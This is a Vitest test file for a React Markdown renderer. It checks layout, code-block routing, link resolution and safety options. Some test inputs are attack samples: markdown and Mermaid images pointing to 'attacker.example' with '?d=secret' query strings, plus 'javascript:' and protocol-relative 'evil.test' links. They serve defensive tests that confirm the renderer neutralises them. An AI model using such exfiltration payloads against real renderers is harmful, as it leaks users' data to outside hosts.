// @vitest-environment happy-dom
// Copyright Thales 2026
//
// Licensed under the Apache License, Version 2.0 (the "License");
// you may not use this file except in compliance with the License.
// You may obtain a copy of the License at
//
//     http://www.apache.org/licenses/LICENSE-2.0
//
// Unless required by applicable law or agreed to in writing, software
// distributed under the License is distributed on an "AS IS" BASIS,
// WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
// See the License for the specific language governing permissions and
// limitations under the License.

// Coverage centres on block-vs-inline routing: a fence is a block whether or
// not it carries a language, and only backtick spans reach the inline path.
// The block renderers are stubbed so the test exercises the routing alone.

import { act } from "react";
import { createRoot, type Root } from "react-dom/client";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { MarkdownRenderer } from "./MarkdownRenderer";
import styles from "./MarkdownRenderer.module.css";

vi.mock("../CodeBlock/CodeBlock", () => ({
  CodeBlock: ({ code, language, inline }: { code: string; language?: string; inline?: boolean }) => (
    <span data-code-block data-inline={inline ? "1" : "0"} data-language={language ?? ""}>
      {code}
    </span>
  ),
}));

vi.mock("../MermaidBlock/MermaidBlock", () => ({
  MermaidBlock: ({ code }: { code: string }) => <span data-mermaid-block>{code}</span>,
}));

vi.mock("../MindMapBlock", () => ({
  MindMapBlock: ({ code, language }: { code: string; language: string }) => (
    <span data-mindmap-block data-language={language}>
      {code}
    </span>
  ),
}));

vi.mock("../../../../../common/config", () => ({ getConfig: () => ({ frontend_basename: "/fred/" }) }));

let container: HTMLDivElement;
let root: Root;

beforeEach(() => {
  container = document.createElement("div");
  document.body.appendChild(container);
  root = createRoot(container);
});

afterEach(() => {
  act(() => root.unmount());
  container.remove();
});

function render(text: string) {
  act(() => root.render(<MarkdownRenderer text={text} />));
}

const codeBlocks = () => Array.from(container.querySelectorAll<HTMLElement>("[data-code-block]"));

describe("MarkdownRenderer layout variants", () => {
  it.each([false, true])("keeps announcement text inline with compact=%s", (compact) => {
    act(() => root.render(<MarkdownRenderer text="Read **this announcement**" inline compact={compact} />));
    const wrapper = container.querySelector("[data-copyable-content]");
    expect(wrapper?.tagName).toBe("SPAN");
    expect(wrapper?.querySelector("p")).toBeNull();
    expect(wrapper?.querySelector("strong")?.textContent).toBe("this announcement");
    expect(wrapper?.classList.contains(styles.inline)).toBe(true);
    expect(wrapper?.classList.contains(styles.compact)).toBe(compact);
  });

  it("keeps compact full-width catalogs as block content", () => {
    act(() => root.render(<MarkdownRenderer text={"## Catalog\n\nTable description"} compact fullWidth />));
    const wrapper = container.querySelector("[data-copyable-content]");
    expect(wrapper?.tagName).toBe("DIV");
    expect(wrapper?.querySelector("h2")?.textContent).toBe("Catalog");
    expect(wrapper?.querySelector("p")?.textContent).toBe("Table description");
    expect(wrapper?.classList.contains(styles.compact)).toBe(true);
    expect(wrapper?.classList.contains(styles.fullWidth)).toBe(true);
  });

  it.each([false, true])("opens links in a new tab only when asked (linksInNewTab=%s)", (linksInNewTab) => {
    act(() => root.render(<MarkdownRenderer text="[Docs](https://example.com)" linksInNewTab={linksInNewTab} />));
    const link = container.querySelector("a")!;
    expect(link.getAttribute("href")).toBe("https://example.com");
    expect(link.getAttribute("target")).toBe(linksInNewTab ? "_blank" : null);
    expect(link.getAttribute("rel")).toBe(linksInNewTab ? "noopener noreferrer" : null);
  });
});

describe("MarkdownRenderer external images", () => {
  const origin = window.location.origin;

  it("renders an external image as a link instead of loading it", () => {
    act(() =>
      root.render(<MarkdownRenderer text="![leak](https://attacker.example/x.png?d=secret)" externalImagesAsLinks />),
    );
    expect(container.querySelector("img")).toBeNull();
    const link = container.querySelector("a")!;
    expect(link.getAttribute("href")).toBe("https://attacker.example/x.png?d=secret");
    expect(link.getAttribute("target")).toBe("_blank");
    expect(link.getAttribute("rel")).toBe("noopener noreferrer");
    expect(link.textContent).toBe("leak");
  });

  it("labels an external image without alt text by its host", () => {
    act(() => root.render(<MarkdownRenderer text="![](https://attacker.example/x.png)" externalImagesAsLinks />));
    expect(container.querySelector("a")?.textContent).toBe("attacker.example");
  });

  it.each(["/logo.png", `${origin}/logo.png`])("still renders the same-origin image %s", (src) => {
    act(() => root.render(<MarkdownRenderer text={`![logo](${src})`} externalImagesAsLinks />));
    expect(container.querySelector("img")?.getAttribute("src")).toBe(src);
    expect(container.querySelector("a")).toBeNull();
  });

  it("lets a custom image renderer take precedence", () => {
    const Custom = ({ src }: { src?: string }) => <span data-custom-image>{src}</span>;
    act(() =>
      root.render(
        <MarkdownRenderer text="![x](https://attacker.example/x.png)" externalImagesAsLinks imageRenderer={Custom} />,
      ),
    );
    expect(container.querySelector("[data-custom-image]")?.textContent).toBe("https://attacker.example/x.png");
    expect(container.querySelector("a")).toBeNull();
  });

  it.each([
    'flowchart TD\n  A@{ img: "https://attacker.example/leak.png?d=secret" }',
    "flowchart TD\n  A[\"<img src='//attacker.example/leak.png'>\"]",
  ])("shows a diagram naming an external address as source: %s", (diagram) => {
    act(() => root.render(<MarkdownRenderer text={"```mermaid\n" + diagram + "\n```"} externalImagesAsLinks />));
    expect(container.querySelector("[data-mermaid-block]")).toBeNull();
    expect(container.textContent).toContain("attacker.example");
  });

  it("still renders a diagram without external addresses", () => {
    act(() =>
      root.render(<MarkdownRenderer text={"```mermaid\nflowchart TD\n  A --> B\n```"} externalImagesAsLinks />),
    );
    expect(container.querySelector("[data-mermaid-block]")).not.toBeNull();
  });

  it("keeps external images as images by default", () => {
    act(() => root.render(<MarkdownRenderer text="![x](https://example.com/x.png)" />));
    expect(container.querySelector("img")?.getAttribute("src")).toBe("https://example.com/x.png");
  });
});

describe("MarkdownRenderer code routing", () => {
  it("renders a fence without a language as a plaintext block", () => {
    render("répète :\n```\nAAA\nBBB\n```\n");
    const [block] = codeBlocks();
    expect(block).toBeDefined();
    expect(block.dataset.inline).toBe("0");
    expect(block.dataset.language).toBe("");
    expect(block.textContent).toBe("AAA\nBBB");
    expect(container.querySelector("pre")).toBeNull();
  });

  it("renders a fence with a language as a block carrying that language", () => {
    render("```python\nprint(1)\n```\n");
    const [block] = codeBlocks();
    expect(block.dataset.inline).toBe("0");
    expect(block.dataset.language).toBe("python");
    expect(block.textContent).toBe("print(1)");
  });

  it("renders an indented code block as a block", () => {
    render("Texte :\n\n    AAA\n    BBB\n");
    const [block] = codeBlocks();
    expect(block.dataset.inline).toBe("0");
    expect(block.textContent).toBe("AAA\nBBB");
  });

  it("renders a backtick span as inline code", () => {
    render("appelle `foo()` puis continue");
    const [inline] = codeBlocks();
    expect(inline.dataset.inline).toBe("1");
    expect(inline.textContent).toBe("foo()");
  });

  it("routes mermaid and mindmap fences to their dedicated blocks", () => {
    render("```mermaid\ngraph TD; A-->B\n```\n\n```mindmap\nroot\n```\n");
    expect(container.querySelector("[data-mermaid-block]")?.textContent).toBe("graph TD; A-->B");
    const mindmap = container.querySelector<HTMLElement>("[data-mindmap-block]");
    expect(mindmap?.dataset.language).toBe("mindmap");
    expect(codeBlocks()).toHaveLength(0);
  });

  it("keeps a streaming diagram's source private until its complete fence can render", () => {
    const source = "sequenceDiagram\nparticipant A as Équipe\nA->>A: Valider";
    act(() => root.render(<MarkdownRenderer text={`\`\`\`mermaid\n${source}`} streaming />));
    expect(container.querySelector('[role="status"]')).not.toBeNull();
    expect(container.textContent).not.toContain("sequenceDiagram");
    expect(codeBlocks()).toHaveLength(0);
    expect(container.querySelector("[data-mermaid-block]")).toBeNull();
    act(() => root.render(<MarkdownRenderer text={`\`\`\`mermaid\n${source}\n\`\`\``} streaming />));
    expect(container.querySelector('[role="status"]')).toBeNull();
    expect(container.querySelector("[data-mermaid-block]")?.textContent).toBe(source);
  });
});

it("keeps untrusted document diagrams as inert code, including Mermaid image nodes", () => {
  const text =
    '```mermaid\nflowchart LR\nA@{ img: "https://example.invalid/tracker.png" }\n```\n\n```mindmap\nroot\n```';
  act(() => root.render(<MarkdownRenderer text={text} diagramsAsCode />));
  expect(container.querySelector("[data-mermaid-block], [data-mindmap-block], img")).toBeNull();
  expect(codeBlocks()).toHaveLength(2);
  act(() => root.render(<MarkdownRenderer text={text} />));
  expect(container.querySelector("[data-mermaid-block]")).not.toBeNull();
});

describe("source paths in Markdown", () => {
  it.each([false, true])("resolves source links before custom renderers (custom=%s)", (custom) => {
    const hrefs = [
      "/team/space/wiki/page",
      "/fred/team/space/wiki/page",
      "/documents/doc",
      "/control-plane/v1/spaces/s/sessions/c/files/d/content",
      "https://example.com/a",
    ];
    act(() =>
      root.render(
        <MarkdownRenderer
          text={hrefs.map((href) => `[Source](${href})`).join("\n\n")}
          linkRenderer={custom ? (props) => <a {...props} data-custom="yes" /> : undefined}
        />,
      ),
    );
    expect(Array.from(container.querySelectorAll("a"), (a) => a.getAttribute("href"))).toEqual([
      "/fred/team/space/wiki/page",
      "/fred/team/space/wiki/page",
      "/fred/documents/doc",
      hrefs[3],
      hrefs[4],
    ]);
  });

  it("keeps unsafe schemes and protocol-relative paths inert", () => {
    render("[Scheme](javascript:alert) [Host](//evil.test/x) [Slash](/%5Cevil.test/x)");
    const links = Array.from(container.querySelectorAll("a"));
    expect(links[0].getAttribute("href")).toBeNull();
    expect(links[1].getAttribute("href")).toBe("");
  });

  it("keeps document-local references as text and leaves images alone", () => {
    act(() =>
      root.render(
        <MarkdownRenderer text="[Wiki](/team/space/wiki/page) ![Image](/documents/image.png)" localLinksAsText />,
      ),
    );
    expect(container.querySelector("a")).toBeNull();
    expect(container.querySelector("img")?.getAttribute("src")).toBe("/documents/image.png");
  });
});

describe("native fenced projections", () => {
  it("renders an explicitly supported block in place and preserves adjacent human text", () => {
    const renderBlock = vi.fn((code: string, language?: string) =>
      language === "fred-workspace" && code === "case" ? <section data-register>Current facts</section> : null,
    );
    act(() =>
      root.render(
        <MarkdownRenderer
          text={"Before **human text**\n\n```fred-workspace\ncase\n```\n\nAfter human text\n\n```sql\nSELECT 1\n```"}
          codeBlockRenderer={renderBlock}
        />,
      ),
    );
    expect(container.querySelector("[data-register]")?.textContent).toBe("Current facts");
    expect(container.textContent).toContain("Before human text");
    expect(container.textContent).toContain("After human text");
    expect(codeBlocks().map((node) => node.dataset.language)).toEqual(["sql"]);
  });

  it("keeps markers inert without an explicit renderer, including nested code examples", () => {
    render("```fred-workspace\ncase\n```");
    expect(codeBlocks()[0]?.dataset.language).toBe("fred-workspace");
    const renderBlock = vi.fn(() => null);
    act(() =>
      root.render(
        <MarkdownRenderer text={"````markdown\n```fred-workspace\ncase\n```\n````"} codeBlockRenderer={renderBlock} />,
      ),
    );
    expect(renderBlock).toHaveBeenCalledExactlyOnceWith("```fred-workspace\ncase\n```", "markdown");
    expect(container.querySelector("[data-register]")).toBeNull();
  });
});
